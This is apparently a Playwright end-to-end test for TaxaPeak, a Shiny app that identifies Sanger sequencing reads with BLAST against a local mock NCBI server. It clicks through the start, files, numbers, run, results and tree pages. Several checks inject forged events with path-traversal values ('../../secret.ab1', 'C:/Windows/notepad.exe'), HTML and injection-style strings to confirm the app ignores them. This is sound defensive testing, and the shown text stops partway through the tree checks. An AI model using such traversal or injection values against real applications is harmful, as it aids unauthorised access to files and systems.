#!/usr/bin/env python3
"""
TaxaPeak click-through test: a real browser goes through every page.

    python3 tests/test_browser.py --input <folder with .ab1 files> [--shots <folder>] [--rscript <path>]

It starts a fake NCBI (tests/mock_ncbi_server.py) and the app on this computer,
then clicks: Start -> Your files -> Your numbers (with the traces, and getting
BLAST+ from a fake NCBI download folder if BLAST+ is installed here) -> Run (full
run with BLAST against the fake NCBI) -> Results (every tab) -> Learn. Nothing is
sent to NCBI.
The names in the results are made up by the fake NCBI - they are not real
identifications.

Needs: Python 3 with the 'playwright' package and a Chromium for it, and R with
the packages of the app (run the setup first). Results go to a temporary folder.
"""
import argparse, json, os, shutil, subprocess, sys, tempfile, time, urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ap = argparse.ArgumentParser()
ap.add_argument("--input", required=True)
ap.add_argument("--shots", default="")
ap.add_argument("--rscript", default=shutil.which("Rscript") or "Rscript")
ap.add_argument("--scale", type=float, default=1)
a = ap.parse_args()

APP_PORT, NCBI_PORT, EVIL_PORT, LAUNCH_PORT = 7788, 8791, 7790, 7801
SECRET_KEY = "SECRETKEY0123456789abcdef0123456789ab"       # a made-up key: it must never reach a page or a file
tmp = tempfile.mkdtemp(prefix="taxapeak_browser_")
out_dir = os.path.join(tmp, "Output")
env = dict(os.environ,
           TAXAPEAK_TEST_BLAST_URL=f"http://127.0.0.1:{NCBI_PORT}/Blast.cgi",
           TAXAPEAK_TEST_EUTILS_URL=f"http://127.0.0.1:{NCBI_PORT}/entrez/eutils/",
           TAXAPEAK_TEST_FAST="1", TAXAPEAK_CONFIG_DIR=os.path.join(tmp, "cfg"),
           TAXAPEAK_RENVIRON=os.path.join(tmp, "Renviron"), NCBI_EMAIL="", NCBI_API_KEY=SECRET_KEY,
           TAXAPEAK_BLAST_HOME=os.path.join(tmp, "blast"))
lib = os.path.join(ROOT, "library")
# "BLAST on this computer": a fake NCBI download folder with BLAST+ and a tiny 16S database (needs BLAST+ here)
FTP_PORT = 8799
ftp = None
if all(shutil.which(t) for t in ("blastn", "blastdbcmd", "makeblastdb")):
    fx = os.path.join(tmp, "blastfx").replace("\\", "/")
    rfx = ("source('%s'); set.seed(3); s <- vapply(1:3, function(i) paste(sample(c('A','C','G','T'), 900, TRUE), collapse = ''), ''); "
           "names(s) <- paste0('NR_00000', 1:3, '.1 Testus example', 1:3, ' 16S ribosomal RNA'); dir.create('%s'); "
           "source('%s'); w <- tp_make_blast_fixture('%s', s); cat(w)") % (
        os.path.join(ROOT, "app", "code", "blastlocal.R").replace("\\", "/"), fx,
        os.path.join(ROOT, "tests", "blast_fixture.R").replace("\\", "/"), fx)
    www = subprocess.run([a.rscript, "-e", rfx], capture_output=True, text=True).stdout.strip()
    if www and os.path.isdir(www):
        ftp = subprocess.Popen([sys.executable, "-m", "http.server", str(FTP_PORT), "--bind", "127.0.0.1", "--directory", www],
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        env["TAXAPEAK_TEST_BLAST_FTP"] = f"http://127.0.0.1:{FTP_PORT}"
# public example 16S sequences (shipped with the DECIPHER package) play the type strains on the Tree page
example = os.path.join(tmp, "example16S.fasta")
rcode = ("f <- system.file('extdata', 'Bacteria_175seqs.fas', package = 'DECIPHER'); "
         "if (nzchar(f)) writeLines(gsub('[-.]', '', readLines(f)[1:120]), '%s')") % example.replace("\\", "/")
subprocess.run([a.rscript, "-e", ("lib <- file.path('%s', 'library', paste0(R.version$major, '.', sub('\\\\..*$', '', R.version$minor))); "
                                  "if (dir.exists(lib)) .libPaths(c(lib, .libPaths())); " % ROOT.replace("\\", "/")) + rcode],
               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
have_refs = os.path.exists(example)
mock = subprocess.Popen([sys.executable, os.path.join(ROOT, "tests", "mock_ncbi_server.py"), "--port", str(NCBI_PORT),
                         "--fixtures", os.path.join(ROOT, "tests", "fixtures"), "--waits", "2"] +
                        (["--nuccore-fasta", example] if have_refs else []),
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
code = ("lib <- file.path('%s', 'library', paste0(R.version$major, '.', sub('\\\\..*$', '', R.version$minor))); "
        "if (dir.exists(lib)) .libPaths(c(lib, .libPaths())); "
        "shiny::runApp('%s', port = %d, launch.browser = FALSE)") % (ROOT.replace("\\", "/"), os.path.join(ROOT, "app").replace("\\", "/"), APP_PORT)
app = subprocess.Popen([a.rscript, "-e", code], env=env, stdout=open(os.path.join(tmp, "app.log"), "w"), stderr=subprocess.STDOUT)

n_pass = n_fail = 0
def check(desc, ok):
    global n_pass, n_fail
    if ok: n_pass += 1; print("  PASS  " + desc)
    else:  n_fail += 1; print("  FAIL  " + desc)

try:
    url = f"http://127.0.0.1:{APP_PORT}/"
    for _ in range(120):
        try:
            urllib.request.urlopen(url, timeout=1); break
        except Exception:
            time.sleep(0.5)
    from playwright.sync_api import sync_playwright
    problems = []
    with sync_playwright() as p:
        b = p.chromium.launch()
        page = b.new_context(viewport={"width": 1320, "height": 900}, device_scale_factor=a.scale).new_page()
        page.on("pageerror", lambda e: problems.append(str(e)))
        csp = []
        page.on("console", lambda m: csp.append(m.text) if "Content Security Policy" in m.text or "Content-Security-Policy" in m.text else None)
        def idle(t=600):
            page.wait_for_timeout(t)
            for _ in range(240):
                if not page.evaluate("() => document.documentElement.classList.contains('shiny-busy')"): break
                page.wait_for_timeout(250)
            page.wait_for_timeout(250)
        def shot(name, full=True):
            if a.shots:
                os.makedirs(a.shots, exist_ok=True)
                page.screenshot(path=os.path.join(a.shots, name + ".png"), full_page=full)
        def nav(pg):
            page.click(f".tp-nav [data-goto={pg}]"); idle()
        active = lambda: page.evaluate("() => document.querySelector('.tp-nav a.active').getAttribute('data-goto')")
        tiles = lambda sel: [t.inner_text().replace("\n", " ") for t in page.query_selector_all(sel + " .tp-tile")]

        print("\n== Start ==")
        page.goto(url); page.wait_for_selector(".tp-hero"); idle()
        check("the start page opens", "TaxaPeak" in page.inner_text(".tp-hero") and active() == "start")
        check("the checks say that everything is installed", "packages are installed" in page.inner_text("#start_checks"))
        check("a missing NCBI e-mail is pointed out", "No e-mail for NCBI" in page.inner_text("#start_checks"))
        page.fill("#ncbi_email", "not-an-email"); page.click("#save_ncbi"); idle()
        check("a wrong e-mail address is refused", "does not look like" in page.inner_text("#ncbi_saved"))
        page.fill("#ncbi_email", "student@university.edu"); page.click("#save_ncbi"); idle()
        check("the e-mail is saved (in the personal .Renviron, not in the app folder)",
              "Saved" in page.inner_text("#ncbi_saved") and "student@university.edu" in open(env["TAXAPEAK_RENVIRON"]).read())
        shot("01_start")

        print("\n== Your files ==")
        nav("files")
        page.fill("#input_dir", os.path.join(tmp, "no_such_folder")); page.click("#scan"); idle()
        check("a folder that does not exist gives a plain message", "does not exist" in page.inner_text("#scan_message"))
        page.fill("#input_dir", a.input); page.click("#scan"); idle(1500)
        t = tiles("#scan_tiles")
        n_samples = int([x for x in t if x.endswith(" samples")][0].split()[0])
        check(f"the folder is read ({t[0]}, {n_samples} samples)", n_samples > 0 and "Found" in page.inner_text("#scan_message"))
        check("a results folder is suggested next to the input folder", page.input_value("#output_dir").endswith("Output"))
        check("the table of file names is shown", page.locator("#scan_table tbody tr").count() > 0)
        page.fill("#output_dir", out_dir)
        page.click("details.tp-more summary >> nth=0"); idle(300)
        check("there is no own file-name pattern any more (reads with other names are ticked into pairs)", page.locator("#custom_pattern").count() == 0)
        ctrl0 = page.input_value("#control_pattern")
        page.fill("#control_pattern", "(["); page.click("#apply_patterns"); idle()
        check("a broken pattern for negative controls is refused", "not a valid" in page.inner_text("#pattern_message"))
        page.fill("#control_pattern", ctrl0); page.click("#apply_patterns"); idle()
        shot("02_files")

        print("\n== Your own choice of forward and reverse reads ==")
        sel = lambda r, d: f'select[data-choice-row="{r}"][data-choice-what="{d}"]'
        state = lambda r: page.inner_text(f'[data-choice-state="{r}"]')
        check("one row per sample, each with a forward and a reverse dropdown",
              page.locator("[data-choice-tr]").count() == n_samples and page.locator("select[data-choice-row]").count() == 2 * n_samples)
        rev = page.evaluate(f"() => [...document.querySelectorAll('{sel(1, 'F')} option')].filter(o => /\\(reverse\\)/.test(o.textContent))[0].value")
        fwd = page.evaluate(f"() => [...document.querySelectorAll('{sel(1, 'R')} option')].filter(o => /\\(forward\\)/.test(o.textContent))[0].value")
        page.select_option(sel(1, "F"), rev); idle()
        check("taking the reverse read as forward leaves the sample with one read, and says so",
              state(1) == "your choice - forward only" and "none left" in page.evaluate(f"() => document.querySelector('{sel(1, 'R')} option[value=auto]').textContent"))
        page.select_option(sel(1, "R"), fwd); idle()
        check("swapping forward and reverse is accepted", state(1) == "your choice" and "Your own choice is used" in page.inner_text("#choice_summary"))
        whole = page.evaluate(f"() => document.querySelector('{sel(1, 'F')}').selectedOptions[0].getAttribute('data-file')")
        check("under the dropdown the whole file name of the chosen read is shown",
              whole.endswith(".ab1") and page.inner_text('[data-choice-file="1F"]').strip() == whole and
              page.inner_text('[data-choice-file="2F"]').strip().endswith(".ab1"))
        page.uncheck(f'input[data-choice-row="2"][data-choice-what="use"]'); idle()
        t2 = tiles("#scan_tiles")
        check("a sample can be left out, and the tiles count it", state(2) == "left out" and f"{n_samples - 1} samples" in t2)
        for bad in ("c99999", "../../secret.ab1", "C:/Windows/notepad.exe"):
            page.evaluate("v => Shiny.setInputValue('read_choice', {row: 3, what: 'F', value: v}, {priority: 'event'})", bad); idle(400)
        page.evaluate("() => Shiny.setInputValue('read_choice', {row: 9999, what: 'use', value: 'no'}, {priority: 'event'})"); idle(400)
        check("a read that is not offered, a path or a row that does not exist is ignored", state(3) == "automatic" and "1 left out" in page.inner_text("#choice_summary"))
        page.click("#choice_quality"); idle(2500)
        check("'Read every trace' adds good bases to every read and keeps your choice",
              "good bases" in page.evaluate(f"() => document.querySelector('{sel(3, 'F')} option[value=auto]').textContent") and state(1) == "your choice")
        sid3 = page.get_attribute('[data-choice-tr="3"]', "data-id")
        mine = page.evaluate("id => [...document.querySelectorAll('[data-pair-tr]')].filter(tr => tr.cells[2].textContent.endsWith('of sample ' + id)).map(tr => tr.getAttribute('data-pair-tr'))", sid3)
        for t3 in mine: page.check(f'input[data-pair-tick="{t3}"]'); idle(300)
        check("ticking the two reads of a sample offers to pair them, forward first, under the name of that sample (it keeps no read)",
              len(mine) == 2 and "Pair the ticked reads" in page.inner_text("#pair_builder") and page.input_value("#pair_name") == sid3)
        sid4 = page.get_attribute('[data-choice-tr="4"]', "data-id")
        page.fill("#pair_name", sid4); page.click("#pair_make"); idle()
        check("a name that another sample of that folder has is refused", "already a sample" in page.inner_text("#pair_builder"))
        page.fill("#pair_name", "Own1"); page.click("#pair_make"); idle(1200)
        n_rows = page.locator("[data-choice-tr]").count()
        check("the pair moves into the table below as a sample of its own, and goes on to the run",
              n_rows == n_samples + 1 and "Own1" in page.inner_text(f'[data-choice-tr="{n_rows}"]') and state(n_rows) == "your choice" and
              state(3) == "reads used elsewhere" and all(page.inner_text(f'[data-pair-where="{t3}"]').startswith("sample Own1") for t3 in mine) and
              page.locator("input[data-pair-tick]:checked").count() == 0 and "1 pair you made" in page.inner_text("#choice_summary"))
        check("the reads you paired leave the list 'Make pairs yourself'", all(page.locator(f'[data-pair-tr="{t3}"]').is_hidden() for t3 in mine))
        page.check("#pair_show_placed"); idle(300)
        check("... and come back when 'show them' is ticked", all(page.locator(f'[data-pair-tr="{t3}"]').is_visible() for t3 in mine))
        page.uncheck("#pair_show_placed"); idle(300)
        page.click(f'[data-choice-rename="{n_rows}"]'); idle(200)
        box_text = page.inner_text(f'[data-rename-box="{n_rows}"]')
        check("renaming a pair shows the whole names of its reads", all(page.evaluate(f"() => document.querySelector('[data-pair-tr=\"{t3}\"] b').textContent") in box_text for t3 in mine))
        page.fill(f'[data-rename-input="{n_rows}"]', sid4); page.click(f'[data-rename-save="{n_rows}"]'); idle()
        check("a pair you made cannot be renamed to a name that is taken", "already" in page.inner_text(f'[data-rename-msg="{n_rows}"]'))
        page.fill(f'[data-rename-input="{n_rows}"]', "Own2"); page.press(f'[data-rename-input="{n_rows}"]', "Enter"); idle(1000)
        check("... and can be renamed", "Own2" in page.inner_text(f'[data-choice-tr="{n_rows}"]') and "Own1" not in page.inner_text(f'[data-choice-tr="{n_rows}"]'))
        three = page.evaluate("() => [...document.querySelectorAll('input[data-pair-tick]')].filter(b => b.offsetParent !== null).slice(0, 3).map(b => b.getAttribute('data-pair-tick'))")
        for t3 in three: page.check(f'input[data-pair-tick="{t3}"]'); idle(200)
        check("more than two ticked reads are not paired", "not more" in page.inner_text("#pair_builder") and page.locator("#pair_make").count() == 0)
        for t3 in three: page.uncheck(f'input[data-pair-tick="{t3}"]'); idle(200)
        page.evaluate("() => Shiny.setInputValue('pair_ticks', [99999, -1], {priority: 'event'})"); idle(400)
        check("ticks of reads that are not in the list are ignored", "Nothing ticked" in page.inner_text("#pair_builder"))
        page.locator("#choice_card").scroll_into_view_if_needed()
        shot("02c_files_pairs", full=False)
        page.click(f'[data-choice-remove="{n_rows}"]'); idle(1000)
        check("'Remove this pair' gives the reads back to their sample",
              page.locator("[data-choice-tr]").count() == n_samples and state(3) == "automatic")
        mine4 = page.evaluate("id => [...document.querySelectorAll('[data-pair-tr]')].filter(tr => tr.cells[2].textContent.endsWith('of sample ' + id)).map(tr => tr.getAttribute('data-pair-tr'))", sid4)
        page.check(f'input[data-pair-tick="{mine4[0]}"]'); idle(500)
        check("one ticked read of a sample can be used alone for that sample", "Use only this read for sample " + sid4 in page.inner_text("#pair_builder"))
        page.click("#pair_only"); idle(1000)
        check("... the sample then keeps only that read", state(4) in ("your choice - forward only", "your choice - reverse only") and
              page.locator("input[data-pair-tick]:checked").count() == 0)
        nav("run")
        check("the Run page says that your choice is used", "Your own choice of forward and reverse reads is used" in page.inner_text("#run_plan"))
        nav("files")
        page.locator("#choice_card").scroll_into_view_if_needed()
        shot("02b_files_choice", full=False)
        page.click("#choice_reset"); idle(800)
        check("'All back to automatic' undoes every choice", state(1) == "automatic" and state(2) == "automatic" and
              "paired automatically" in page.inner_text("#choice_summary") and f"{n_samples} samples" in " ".join(tiles("#scan_tiles")))
        # names the pipeline does not understand: TaxaPeak reads them itself and suggests samples
        # (not real traces: a real .ab1 file also holds its sample name, which the pipeline would read instead)
        odd = os.path.join(tmp, "odd_names", "Run1"); os.makedirs(odd, exist_ok=True)
        for dst in ["Swab12F.ab1", "Swab12R.ab1", "Tube15.GoFw.ab1", "Tube15.GoRv.ab1", "lonelyread.ab1"]:
            with open(os.path.join(odd, dst), "w") as fh: fh.write("not a trace: " + dst)
        page.fill("#input_dir", os.path.dirname(odd)); page.click("#scan"); idle(1500)
        check("names the pipeline does not understand are counted", "5" in " ".join(t for t in tiles("#scan_tiles") if "not understood" in t))
        sug = page.inner_text(".tp-suggest")
        check("TaxaPeak reads them itself: two pairs (Swab12F/R, Tube15.GoFw/GoRv) and one single read are suggested",
              "2 pairs, 1 single read" in sug and "Swab12" in sug and "Tube15" in sug and "lonelyread" in sug and "one read" in sug)
        page.click('[data-pair-accept="all"]'); idle(1200)
        check("'Accept all' makes three samples of them, ready for the run", page.locator("[data-choice-tr]").count() == 3 and
              "3 samples" in " ".join(tiles("#scan_tiles")) and "2 pairs you made" not in page.inner_text("#choice_summary") and
              "3 pairs you made" in page.inner_text("#choice_summary"))
        # names the pipeline reads wrongly: its F/R-first pattern reads R1-3_27F as "reverse read of sample 1".
        # TaxaPeak reads the folder as a whole, finds the primer pairs and offers its reading
        mis = os.path.join(tmp, "misread_names", "Run1"); os.makedirs(mis, exist_ok=True)
        for nm in ["R1-3", "R1-4", "F2-1", "F2-2"]:
            for pr in ["27F", "1492R"]:
                with open(os.path.join(mis, f"{nm}_{pr}.ab1"), "w") as fh: fh.write(f"not a trace: {nm} {pr}")
        page.fill("#input_dir", os.path.dirname(mis)); page.click("#scan"); idle(2000)
        card = page.inner_text("#name_card")
        check("'How the file names were read' shows the way of naming and finds the folder the pipeline reads wrongly",
              "The sample, and the primer (27F / 1492R)" in card and "TaxaPeak: 4 pairs; the pipeline: 0 pairs" in card and
              "the pipeline read sample 2, forward; TaxaPeak reads sample F2-1, reverse" in card)
        check("... while the pipeline's reading gives 2 samples and no pair", "2 samples" in " ".join(tiles("#scan_tiles")) and
              "0 with forward + reverse" in " ".join(tiles("#scan_tiles")))
        page.locator("#name_card").scroll_into_view_if_needed()
        shot("02c_files_names", full=False)
        page.click('[data-name-use="1"]'); idle(1500)
        rows_now = page.evaluate("() => [...document.querySelectorAll('[data-choice-tr]')].map(tr => tr.innerText)")
        check("'Use TaxaPeak's reading': four samples, each with a forward and a reverse read",
              "4 samples" in " ".join(tiles("#scan_tiles")) and "4 with forward + reverse" in " ".join(tiles("#scan_tiles")) and
              all(any(nm in r for r in rows_now) for nm in ["R1-3", "R1-4", "F2-1", "F2-2"]) and
              "TaxaPeak's reading is used for 1 folder (8 reads)" in page.inner_text("#name_card"))
        nav("run")
        check("the Run page says that TaxaPeak's reading of the names is used", "TaxaPeak's reading of your file names is used" in page.inner_text("#run_plan"))
        nav("files")
        for bad in ["{what: 'use', k: '999'}", "{what: 'use', k: '1; x'}", "{what: '<b>x</b>', k: 'all'}", "'use'", "[1, 2]", "{k: 'all'}"]:
            page.evaluate("v => Shiny.setInputValue('name_reading', eval('(' + v + ')'), {priority: 'event'})", bad); idle(300)
        check("forged 'use TaxaPeak's reading' events change nothing and break nothing",
              "4 samples" in " ".join(tiles("#scan_tiles")) and page.locator("#name_card .shiny-output-error").count() == 0 and
              "TaxaPeak's reading is used for 1 folder" in page.inner_text("#name_card"))
        page.click("[data-name-undo]"); idle(1500)
        check("'Back to the pipeline's reading' undoes it", "2 samples" in " ".join(tiles("#scan_tiles")) and
              page.locator('[data-name-use="1"]').count() == 1)
        page.fill("#input_dir", a.input); page.click("#scan"); idle(1500)
        check("the real folder is read again", f"{n_samples} samples" in " ".join(tiles("#scan_tiles")))
        check("... and for your names the card says the pipeline read them the way TaxaPeak does",
              "The pipeline read every name the way TaxaPeak reads it" in page.inner_text("#name_card"))

        print("\n== Your numbers ==")
        nav("settings")
        idle(1500)
        heads = lambda: page.evaluate("() => [...document.querySelectorAll('.tp-trace-head')].map(e => e.innerText)")
        drawn = lambda: page.evaluate("""() => [...document.querySelectorAll('.tp-trace canvas')].every(c => {
            const d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; let n = 0;
            for (let i = 3; i < d.length; i += 400) if (d[i] > 0) n++; return c.width > 0 && n > 20; })""")
        check("the traces of the first sample are drawn, with where your numbers cut each read",
              page.locator(".tp-trace").count() >= 1 and page.locator(".tp-trace canvas").count() >= 2 and drawn() and
              all("your numbers keep bases" in h or "cut away the whole read" in h for h in heads()) and
              ("joined" in page.inner_text("#trace_join") or "one read" in page.inner_text("#trace_join")))
        h0 = heads()
        page.evaluate("() => { $('#s_trim_qv').data('ionRangeSlider').update({from: 28}); $('#s_trim_qv').trigger('change'); }"); idle(1500)
        check("moving the trimming quality moves the cuts on the traces, next to the recommended ones",
              heads() != h0 and any("recommended:" in h for h in heads()) and "The recommended numbers" in page.inner_text("#trace_join"))
        page.locator(".tp-trim-card").scroll_into_view_if_needed()
        shot("03a_numbers_traces", full=False)
        page.click("#reset_defaults"); idle(1000)
        s1 = page.evaluate("() => $('#trace_sample')[0].selectize.getValue()")
        page.click("#trace_next"); idle(1500)
        check("'next sample' shows the traces of the next sample",
              page.evaluate("() => $('#trace_sample')[0].selectize.getValue()") != s1 and page.locator(".tp-trace").count() >= 1 and drawn())
        b0 = page.evaluate("() => { const c = document.querySelector('.tp-trace-detail'); return c.getAttribute('aria-label'); }")
        page.click(".tp-trace [data-tr-go=end] >> nth=0"); idle(400)
        check("the trace can be moved to your last cut", page.locator(".tp-trace-detail").count() >= 1 and drawn())
        check("BLAST runs on this computer by default", page.is_checked("input[name=s_where][value=local]"))
        if ftp:
            check("until BLAST+ is there, the page says how to get it", "not on this computer yet" in page.inner_text("#blast_local_box"))
            page.click("#blast_get")
            for _ in range(120):
                page.wait_for_timeout(1000)
                bt = page.inner_text("#blast_local_box")
                if "Get a fresh copy" in bt or "did not work" in bt: break
            check("'Get BLAST+ and the 16S database' downloads, checks and sets them up", "16S type-strain database" in bt and "Get a fresh copy" in bt)
        page.check("input[name=s_where][value=ncbi]"); idle()
        check("BLAST at NCBI can be chosen (the run below uses the fake NCBI)", page.is_checked("input[name=s_where][value=ncbi]"))
        page.click("#play_try"); idle(3000)
        check("'Try these numbers' compares with the recommended numbers", "recommended" in page.inner_text("#play_result").lower() and "leave it alone" in page.inner_text("#play_result"))
        page.click("#sweep_go"); idle(6000)
        check("'Show me' draws the range of one number", page.locator("#sweep_plot img").count() == 1 and len(page.inner_text("#sweep_result .tp-banner")) > 20)
        shot("03_numbers")
        page.evaluate("() => { $('#s_trim_qv').data('ionRangeSlider').update({from: 10}); $('#s_trim_qv').trigger('change'); }"); idle(800)
        check("a number outside the safe range shows a STOP sign", "STOP" in page.inner_text("#hint_trim_qv"))
        page.click("#play_try"); idle(3000)
        check("the try says so too", "Outside the safe range" in page.inner_text("#play_result"))
        shot("04_numbers_stop")
        page.click("#reset_defaults"); idle(800)
        check("'Back to the recommended numbers' removes the STOP sign", "STOP" not in page.inner_text("#hint_trim_qv"))

        print("\n== Run ==")
        nav("run")
        check("the plan names the number of samples", f"{n_samples} sample" in page.inner_text("#run_plan"))
        shot("05_run_before")
        page.check("input[name=run_mode][value=full]"); idle()
        check("the BLAST plan explains the waiting", "NCBI asks programs to wait" in page.inner_text("#run_plan"))
        page.click("#run_start"); page.wait_for_timeout(4500)
        check("the run starts and shows its progress", page.locator(".tp-progress").count() == 1 and page.locator("#run_stop").count() == 1)
        check("a lesson is shown while it works", page.locator("#run_lesson .tp-note, #run_lesson .tp-quiz").count() >= 1)
        shot("06_run_working")
        for _ in range(600):
            if active() == "results": break
            page.wait_for_timeout(1000)
        idle(1500)

        print("\n== Results ==")
        check("when the run has finished the Results page opens by itself", active() == "results")
        rt = tiles("#results_top")
        check("tiles: " + " | ".join(rt), len(rt) == 6 and rt[0].startswith(str(n_samples)))
        check("the names table has one row per identified sample", page.locator("#res_names tbody tr").count() >= 1)
        shot("07_results_names")
        for tab, sel in [("charts", "#res_pie img"), ("sample", "#sample_card table"), ("quality", "#res_qc tbody tr"),
                         ("review", "#res_review .tp-card"), ("files", "#res_files .tp-files li")]:
            page.click(f"#res_tab a[data-value={tab}]"); idle(2500 if tab in ("charts", "sample") else 900)
            check(f"tab '{tab}' shows its content", page.locator(sel).count() >= 1)
            if tab == "sample":
                check("chromatograms are drawn for the chosen sample", page.locator("#sample_traces img").count() >= 1)
            shot(f"08_results_{tab}")
        check("the result files exist on disk", os.path.exists(os.path.join(out_dir, "Sanger_Results.xlsx")) and os.path.exists(os.path.join(out_dir, "TaxaPeak_results.rds")))
        page.click("#res_tab a[data-value=quality]"); idle(900)
        too_short = "Too short" in page.inner_text("#res_qc")
        check("samples that failed only for their length are explained above the results, with what a lower minimum would do",
              (not too_short) or ("failed only because" in page.inner_text("#results_top") and "would be long enough" in page.inner_text("#results_top")))
        page.click("#res_tab a[data-value=review]"); idle()
        if page.locator("[data-pick]").count():
            page.click("[data-pick] >> nth=0"); idle(2500)
            check("'Traces' in the check list jumps to that sample", page.locator("#res_tab a[data-value=sample].active").count() == 1)

        print("\n== Tree ==")
        setsel = lambda i, v: page.evaluate("([i, v]) => document.getElementById(i).selectize.setValue(v)", [i, v])
        nav("tree")
        if "not installed" in page.inner_text("#tree_setup"):
            print("  (tree packages not installed - the Tree page is skipped)")
        else:
            check("the Tree page offers the samples of the run", "chosen" in page.inner_text("#tree_count"))
            if not have_refs:
                page.check("input[name=tree_refs][value='0']"); idle()
            shot("09_tree_setup")
            page.click("#tree_build"); idle(4000)
            title = page.inner_text("#tree_result .tp-card-title >> nth=0")
            check("a neighbor-joining tree is built (" + title + ")", "Neighbor-joining tree of" in title)
            check("the tree is drawn", page.locator("#tree_plot img").count() == 1)
            if have_refs:
                check("type strains from (the fake) NCBI are in the tree", "type strain" in page.inner_text("#tree_result .tp-banner >> nth=0"))
            shot("10_tree_phylogram")
            for v in ["cladogram", "fan", "unrooted", "phylogram"]:
                setsel("tree_view", v); idle(1500)
                check(f"view '{v}' is drawn", page.locator("#tree_plot img").count() == 1 and page.locator("#tree_plot.shiny-output-error").count() == 0)
                if v == "cladogram": shot("11_tree_cladogram")
            first_tip = page.evaluate("() => Object.keys(document.getElementById('tree_root').selectize.options)[2]")
            setsel("tree_root", first_tip); idle(1500)
            check("the tree can be rooted on one sequence", page.locator("#tree_plot img").count() == 1 and page.locator("#tree_plot.shiny-output-error").count() == 0)
            check("the identity chart is drawn", page.locator("#tree_identity img").count() == 1)
            page.click("#tree_tab a[data-value=alignment]"); idle(2500)
            aligned = lambda: page.locator("#tree_alignment img").count() == 1 and page.locator("#tree_conservation img").count() == 1
            for _ in range(40):                     # a slow computer can take longer to draw them
                if aligned(): break
                page.wait_for_timeout(500)
            check("the alignment charts are drawn", aligned())
            shot("12_tree_alignment")
            page.click("#tree_tab a[data-value=files]"); idle(800)
            check("the tree files are listed and exist on disk", page.locator("#tree_files_list .tp-files li").count() == 6 and
                  os.path.exists(os.path.join(out_dir, "Sanger_Tree.pdf")) and os.path.exists(os.path.join(out_dir, "Sanger_Tree_NJ.nwk")))

            # your names, colours and groups
            n_tips = page.locator("[data-style-name]").count()
            check("every sequence of the tree can be renamed and put into a group", n_tips >= 3 and page.locator("[data-style-group]").count() == n_tips)
            page.select_option("[data-style-pattern-sel]", "id"); page.click("[data-style-pattern]"); idle(1500)
            names = page.evaluate("() => [...document.querySelectorAll('[data-style-name]')].map(i => i.value)")
            check("'Name them all' gives every sequence a short name", len(names) == n_tips and not any(" | " in n for n in names))
            page.fill("[data-style-newname]", "My group"); page.press("[data-style-newname]", "Enter"); idle(1500)
            key = page.evaluate("() => { const o = [...document.querySelectorAll('[data-style-bulk-group] option')].find(o => o.textContent === 'My group'); return o ? o.value : ''; }")
            check("a group of your own can be made", key != "")
            for t in page.evaluate("() => [...document.querySelectorAll('input[data-style-tick]')].slice(0, 2).map(b => b.getAttribute('data-style-tick'))"):
                page.check(f'input[data-style-tick="{t}"]')
            page.select_option("[data-style-bulk-group]", key); page.click("[data-style-bulk]"); idle(1500)
            groups_now = page.evaluate("() => [...document.querySelectorAll('[data-style-group]')].map(s => s.options[s.selectedIndex].textContent)")
            check("ticked sequences go into it", groups_now.count("My group") == 2 and "2 sequences" in page.inner_text("#tree_style_card"))
            page.evaluate("k => { const c = document.querySelector('[data-style-colour=\"' + k + '\"]'); c.value = '#7f3c8d'; c.dispatchEvent(new Event('change', {bubbles: true})); }", key); idle(1000)
            first = page.locator("[data-style-name]").first
            first.fill("Isolate A <b>1</b>"); first.press("Enter"); idle(1500)
            page.check("[data-style-opt=colour_branches]"); idle(1200)
            check("names, colours and coloured branches are drawn", page.locator("#tree_plot img").count() == 1 and page.locator("#tree_plot.shiny-output-error").count() == 0
                  and page.locator("#tree_style_card b").count() == 0)
            for bad in [{"what": "name", "row": 9999, "value": "x"}, {"what": "group", "row": 1, "key": "nope"}, {"what": "colour", "key": "g1", "value": "red;x"},
                        {"what": "bulk", "rows": [-1, "a"], "key": "g1"}, {"what": "gdel", "key": "g1"}, {"what": "evil"}]:
                page.evaluate("m => Shiny.setInputValue('tree_style', m, {priority: 'event'})", bad); idle(300)
            idle(800)
            check("forged changes of names and groups are ignored", page.locator("#tree_plot.shiny-output-error").count() == 0 and
                  page.evaluate("() => document.querySelector('[data-style-name]').value") == "Isolate A <b>1</b>" and
                  page.locator('[data-style-gname="g1"]').count() == 1)
            page.locator("#tree_style_card").scroll_into_view_if_needed()
            shot("12b_tree_names_colours", full=False)
            # how the tree is drawn: arms of the cladogram, length of the arms, lines, spacing, order
            page.click("details.tp-draw > summary"); idle(400)
            setsel("tree_view", "cladogram"); idle(1200)
            h0 = page.evaluate("() => document.querySelector('#tree_plot').offsetHeight")
            page.check("input[name=tree_draw_arms][value=even]"); idle(1200)
            for sid, v in [("tree_draw_stretch", 50), ("tree_draw_line", 2.5), ("tree_draw_space", 1.6)]:
                page.evaluate("([i, v]) => { $('#' + i).data('ionRangeSlider').update({from: v}); $('#' + i).trigger('change'); }", [sid, v]); idle(1000)
            setsel("tree_draw_order", "large"); idle(1200)
            page.check("#tree_draw_slant"); idle(1500)
            drawn = json.load(open(os.path.join(out_dir, "TaxaPeak_tree_style.json"), encoding="utf-8")).get("draw", {})
            check("the cladogram can be drawn with even arms, shorter arms, thicker lines, more space, another order, slanted - and this is kept",
                  page.locator("#tree_plot img").count() == 1 and page.locator("#tree_plot.shiny-output-error").count() == 0 and
                  page.evaluate("() => document.querySelector('#tree_plot').offsetHeight") > h0 and drawn.get("arms") == "even" and
                  drawn.get("stretch") == 0.5 and drawn.get("line") == 2.5 and drawn.get("space") == 1.6 and drawn.get("order") == "large" and drawn.get("slant") is True)
            for bad in [{"arms": "<x>"}, {"stretch": "9e9"}]:
                page.evaluate("m => Shiny.setInputValue(Object.keys(m)[0] === 'arms' ? 'tree_draw_arms' : 'tree_draw_stretch', Object.values(m)[0], {priority: 'event'})", bad); idle(600)
            idle(1500)
            drawn2 = json.load(open(os.path.join(out_dir, "TaxaPeak_tree_style.json"), encoding="utf-8")).get("draw", {})
            check("... forged drawing values are not taken over", drawn2.get("arms") == "even" and 0.3 <= drawn2.get("stretch", 0) <= 1 and
                  page.locator("#tree_plot.shiny-output-error").count() == 0)
            page.uncheck("#tree_draw_slant"); idle(800)
            setsel("tree_view", "phylogram"); idle(1200)
            # pictures to keep
            page.click("#tree_exp_save"); idle(2500)
